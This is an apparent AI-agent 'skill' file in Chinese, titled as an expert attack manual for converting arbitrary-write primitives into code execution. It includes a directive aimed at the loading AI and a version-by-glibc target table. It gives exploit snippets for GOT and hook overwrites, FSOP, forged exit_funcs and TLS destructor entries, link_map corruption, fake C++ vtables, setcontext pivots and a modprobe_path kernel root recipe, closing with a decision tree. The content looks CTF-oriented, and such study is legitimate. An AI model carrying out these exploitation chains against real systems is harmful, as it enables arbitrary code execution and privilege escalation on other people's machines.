---
name: arbitrary-write-to-rce
description: >-
  任意写转 RCE 手册。当你拥有任意写原语（来自堆利用、格式化字符串或 OOB 写），并需要
  通过针对 GOT、hook、_IO_FILE vtable、exit_funcs、TLS_dtor_list、modprobe_path、.fini_array
  或 C++ vtable 将其转化为代码执行时使用。
---

# SKILL：任意写转代码执行 — 专家攻击手册

> **AI 加载指令**：将任意写原语转化为代码执行的专家技术。按 glibc 版本兼容性组织的每个主要覆写目标：GOT、__malloc_hook、__free_hook、_IO_FILE vtable、__exit_funcs、TLS_dtor_list、_dl_fini、modprobe_path、.fini_array、C++ vtable 与 setcontext gadget。这是“最后一公里”技能。基础模型常常针对已不存在（glibc 2.34 之后）的 hook，或遗漏指针混淆要求。

## 0. 相关路由

- [heap-exploitation](../heap-exploitation/SKILL.md) — 通过堆攻击获得任意写
- [format-string-exploitation](../format-string-exploitation/SKILL.md) — 通过 %n 获得任意写
- [stack-overflow-and-rop](../stack-overflow-and-rop/SKILL.md) — 基于栈的写原语
- [binary-protection-bypass](../binary-protection-bypass/SKILL.md) — 根据保护配置确定哪些目标可用
- [heap-exploitation IO_FILE_EXPLOITATION.md](../heap-exploitation/IO_FILE_EXPLOITATION.md) — 深度 _IO_FILE 结构利用

---

## 1. 按 GLIBC 版本选择目标

| 目标 | glibc < 2.24 | 2.24–2.33 | ≥ 2.34 | 所需知识 |
|---|---|---|---|---|
| GOT 覆写 | 可行（Partial RELRO） | 可行（Partial RELRO） | 可行（Partial RELRO） | 二进制基址 |
| `__malloc_hook` | 可行 | 可行 | **已移除** | libc 基址 |
| `__free_hook` | 可行 | 可行 | **已移除** | libc 基址 |
| `__realloc_hook` | 可行 | 可行 | **已移除** | libc 基址 |
| `_IO_FILE` vtable（直接） | 可行 | vtable 范围检查 | vtable 范围检查 | libc 基址 + 堆 |
| `_IO_FILE`（通过 `_IO_str_jumps`） | N/A | 可行（2.24–2.27） | 已打补丁 | libc 基址 + 堆 |
| `_IO_FILE`（通过 `_IO_wfile_jumps`） | N/A | 可行（≥ 2.28） | 可行 | libc 基址 + 堆 |
| `__exit_funcs` | 可行 | 可行 | 可行 | libc 基址 + 指针 guard |
| `TLS_dtor_list` | N/A | N/A | 可行 | TLS 地址 + 指针 guard |
| `_dl_fini` / link_map | 可行 | 可行 | 可行 | ld.so 基址 |
| `modprobe_path`（内核） | 可行 | 可行 | 可行 | 内核基址 |
| `.fini_array` | 可行 | 可行 | 可行 | 二进制基址（若可写） |
| C++ vtable | 可行 | 可行 | 可行 | 对象地址 + 堆 |
| `setcontext` gadget | 可行 | 可行（2.29 中改变） | 可行 | libc 基址 |
| 栈返回地址 | 始终 | 始终 | 始终 | 栈地址 |

---

## 2. GOT 覆写

**替换全局偏移表中的函数指针。**

### 要求
- Partial RELRO（`.got.plt` 可写）——Full RELRO 完全阻止此攻击

### 常见目标

| 覆写自 | 覆写为 | 触发 |
|---|---|---|
| `printf@GOT` | `system` | 下一次 `printf(user_input)` 且输入 = `/bin/sh` |
| `free@GOT` | `system` | 下一次 `free(ptr)` 且 ptr 指向 `"/bin/sh"` |
| `strlen@GOT` | `system` | 下一次 `strlen(user_input)` |
| `atoi@GOT` | `system` | 下一次 `atoi(user_input)` 且输入 = `"sh"` |
| `puts@GOT` | `system` | 下一次 `puts(user_input)` |
| `exit@GOT` | `main` 或 gadget | 为多次利用创建循环 |
| `__stack_chk_fail@GOT` | `ret` gadget | 消除 canary 检查 |

```python
# Format string GOT overwrite
from pwn import fmtstr_payload
payload = fmtstr_payload(offset, {elf.got['printf']: libc.sym['system']})

# Heap-based GOT overwrite (tcache poisoning)
# Allocate chunk at GOT address → write system address
```

---

## 3. __malloc_hook / __free_hook (glibc < 2.34)

### __malloc_hook

```python
# Overwrite __malloc_hook with one_gadget address
# Triggered by any malloc call (including internal malloc in printf with large format)
write(libc.sym['__malloc_hook'], one_gadget_addr)
# Trigger:
io.sendline('%100000c')  # printf calls malloc internally for large format
```

### __free_hook

```python
# Overwrite __free_hook with system
write(libc.sym['__free_hook'], libc.sym['system'])
# Trigger: free a chunk containing "/bin/sh"
chunk_data = b'/bin/sh\x00'
# ... allocate chunk with this data, then free it
```

### 针对 one_gadget 约束的 Realloc 技巧

```python
# one_gadget often requires specific register/stack state
# realloc pushes registers and adjusts stack before calling __realloc_hook
# Set __malloc_hook = realloc+N (skip some pushes to adjust stack alignment)
# Set __realloc_hook = one_gadget
write(libc.sym['__realloc_hook'], one_gadget)
write(libc.sym['__malloc_hook'], libc.sym['realloc'] + 2)  # +2, +4, +6 etc. to adjust
```

---

## 4. _IO_FILE VTABLE

参见 [IO_FILE_EXPLOITATION.md](../heap-exploitation/IO_FILE_EXPLOITATION.md) 了解完整细节。

### 按版本快速总结

| glibc | 方法 | Vtable 目标 |
|---|---|---|
| < 2.24 | 直接 vtable 覆写 | 将 vtable 指向假表，`system` 位于 `__overflow` 偏移处 |
| 2.24–2.27 | `_IO_str_jumps` | 在有效范围内；`_IO_str_finish` 调用 `_s._free_buffer` |
| ≥ 2.28 | `_IO_wfile_jumps` | 宽字符路径：`_wide_data->_wide_vtable` 未做范围检查 |
| ≥ 2.35 | House of Cat | `_IO_wfile_seekoff` → `_IO_switch_to_wget_mode` → 假宽 vtable 调用 |

### FSOP 触发

```python
# Overwrite _IO_list_all → fake FILE with crafted vtable
# Trigger via exit() or malloc abort → _IO_flush_all_lockp → _IO_OVERFLOW
```

---

## 5. __exit_funcs / __atexit

```c
// __exit_funcs is a linked list of function pointer entries called during exit()
// Each entry contains a flavor (cxa, on, at) and a function pointer
// Function pointers are MANGLED with pointer guard:
//   stored = ROL(ptr ^ __pointer_chk_guard, 0x11)
```

### 利用

```python
# Need: libc base + __pointer_chk_guard value (at fs:[0x30] or leaked)
# 1. Leak or brute-force pointer_guard
# 2. Compute mangled function pointer:
import struct
def mangle(ptr, guard):
    return ((ptr ^ guard) << 0x11 | (ptr ^ guard) >> (64-0x11)) & 0xffffffffffffffff

# 3. Write mangled one_gadget/system to __exit_funcs entry
# 4. Trigger: call exit() or return from main
```

### 不知道指针 Guard 时

如果你能同时覆写函数指针和指针 guard（位于 TLS 的 `fs:[0x30]`）：
1. 将指针 guard 设为 0
2. 将函数指针设为 `ROL(target, 0x11)`
3. 解混淆：`ROR(stored, 0x11) ^ 0 = ROR(ROL(target, 0x11), 0x11) = target`

---

## 6. TLS_dtor_list (glibc ≥ 2.34)

**线程局部析构器列表——2.34 之后的首要目标。**

```c
// Called during __call_tls_dtors() in exit flow
// Each entry: { void (*func)(void *), void *obj, void *next }
// func is MANGLED same as exit_funcs (PTR_DEMANGLE)
```

### 位置

```
TLS area (pointed by fs register on x86-64)
tls_dtor_list is a thread-local variable in libc
Typically at fs:[offset] — offset found via libc symbol or brute-force
```

### 利用

```python
# 1. Leak TLS base address (e.g., via canary leak: canary at fs:[0x28])
# 2. Compute tls_dtor_list address
# 3. Forge a tls_dtor_list entry:
entry = p64(mangled_func_ptr)  # func (mangled with pointer guard)
entry += p64(arg_value)         # obj (passed as argument to func)
entry += p64(0)                 # next = NULL (end of list)
# 4. Write entry to heap, set tls_dtor_list to point to it
# 5. Trigger: exit() → __call_tls_dtors() → func(obj)
```

---

## 7. _dl_fini / LINK_MAP 破坏

### 攻击向量

在 `exit()` 期间，`_dl_fini` 遍历 link_map 列表并调用 `DT_FINI_ARRAY` 条目。

```c
// In _dl_fini:
for each loaded library (link_map entry):
    if l_info[DT_FINI_ARRAY]:
        array = l_addr + l_info[DT_FINI_ARRAY]->d_un.d_ptr
        for each entry in array:
            entry()  // call destructor
```

### 利用

1. 破坏 `link_map` 条目的 `l_addr`（重定位基址）以偏移 FINI_ARRAY 指针
2. 或破坏 `l_info[DT_FINI_ARRAY]` 使其指向假数组
3. 假数组包含目标函数指针（system、one_gadget）
4. 触发：`exit()` → `_dl_fini` → 调用假析构器

**优势**：无需指针混淆（FINI_ARRAY 中的函数指针不做混淆）。

---

## 8. modprobe_path（内核）

**覆写内核的 `modprobe_path` 以 root 身份执行任意命令。**

```python
# 1. Arbitrary kernel write: overwrite modprobe_path ("/sbin/modprobe")
#    with "/tmp/x" (attacker's script)
kernel_write(modprobe_path_addr, b'/tmp/x\x00')

# 2. Prepare script:
# echo '#!/bin/sh' > /tmp/x
# echo 'cat /flag > /tmp/output' >> /tmp/x
# chmod +x /tmp/x

# 3. Trigger: execute a file with unknown binary format
# echo -ne '\xff\xff\xff\xff' > /tmp/trigger
# chmod +x /tmp/trigger
# /tmp/trigger
# → kernel calls modprobe_path ("/tmp/x") as root
```

参见 [kernel-exploitation](../kernel-exploitation/SKILL.md) 了解内核写原语。

---

## 9. .fini_array

**覆写正常程序退出期间调用的析构函数指针。**

```python
# .fini_array contains function pointers called in reverse order during exit
# Typically: [__do_global_dtors_aux, ...]
# Overwrite first entry with target (main for loop, system for RCE)

# Two-stage: .fini_array[0] = main (loop back), .fini_array[1] = <exploit_func>
# First exit: calls .fini_array[1] (exploit_func), then .fini_array[0] (main)
# In main loop: set up final exploit
```

**限制**：在 Full RELRO 二进制中 `.fini_array` 可能是只读的。

---

## 10. C++ VTABLE 覆写

```cpp
// C++ objects with virtual functions have a vptr at offset 0
// vptr → vtable → array of function pointers
// Overwrite vptr to point to fake vtable with controlled function pointers

// Object layout:
// +0x00: vptr → [vtable_entry_0, vtable_entry_1, ...]
// +0x08: member data...
```

```python
# 1. Leak object address and vptr
# 2. Create fake vtable in controlled memory:
fake_vtable = p64(0)              # offset -0x10 (RTTI info)
fake_vtable += p64(0)             # offset -0x08 (RTTI info)
fake_vtable += p64(target_func)   # virtual function 0 → system / one_gadget
fake_vtable += p64(target_func)   # virtual function 1
# 3. Overwrite vptr to point to fake_vtable + 0x10 (skip RTTI prefix)
# 4. Trigger: call virtual function on the object
```

---

## 11. setcontext GADGET

libc 中的 `setcontext` 从 `ucontext_t` 结构加载寄存器——可用作 pivot gadget。

### glibc < 2.29

```c
// setcontext+53: loads registers from [rdi + offsets]
// RDI = first argument = pointer to controlled buffer
// Sets RSP, RIP, and all other registers → full control
```

### glibc ≥ 2.29

```c
// setcontext+61: loads registers from [rdx + offsets]
// Must control RDX, not RDI
// Need an intermediate gadget: mov rdx, [rdi+X]; ... ; call/jmp [rdx+Y]
```

```python
# Common pattern with __free_hook (pre-2.34):
# __free_hook = setcontext + 61
# free(chunk) → setcontext(chunk) where chunk contains fake ucontext
# From ucontext: set RSP to ROP chain, RIP to ret → ROP continues

# Post-2.34: combine with _IO_FILE exploitation
# _IO_FILE vtable call passes fp as first arg → use gadget to move to rdx → setcontext
```

---

## 12. 决策树

```
You have an arbitrary write primitive. What to target?

├── What's the RELRO level?
│   ├── None / Partial → GOT overwrite (simplest, most reliable)
│   │   └── printf→system, free→system, atoi→system
│   └── Full RELRO → GOT read-only, choose alternative:
│
├── What glibc version?
│   ├── < 2.34 (hooks available)
│   │   ├── __free_hook = system → free("/bin/sh") [easiest]
│   │   ├── __malloc_hook = one_gadget → trigger malloc [if constraints met]
│   │   └── __realloc_hook + __malloc_hook realloc trick [adjust stack alignment]
│   │
│   ├── ≥ 2.34 (no hooks)
│   │   ├── Know pointer guard (fs:[0x30])?
│   │   │   ├── YES → __exit_funcs or TLS_dtor_list
│   │   │   └── NO → overwrite pointer guard to 0 first, then exit_funcs
│   │   ├── _IO_FILE + _IO_wfile_jumps (House of Apple 2 / Cat)
│   │   │   └── Need: libc base + heap address + controllable FILE structure
│   │   ├── _dl_fini link_map corruption
│   │   │   └── Need: ld.so base address
│   │   └── .fini_array (if writable)
│   │       └── Need: binary base (no PIE, or PIE base leaked)
│   │
│   └── Any version
│       ├── Stack return address (if stack address known)
│       └── C++ vtable (if targeting C++ object with virtual functions)
│
├── Kernel write primitive?
│   ├── modprobe_path (simplest kernel→root)
│   ├── core_pattern (/proc/sys/kernel/core_pattern)
│   └── Direct cred structure overwrite
│
└── Need to chain read → write → execute?
    └── setcontext gadget: arbitrary write → pivot RSP → ROP chain
        ├── glibc < 2.29: setcontext+53 (uses RDI)
        └── glibc ≥ 2.29: setcontext+61 (uses RDX, need mov rdx, [rdi] gadget)
```
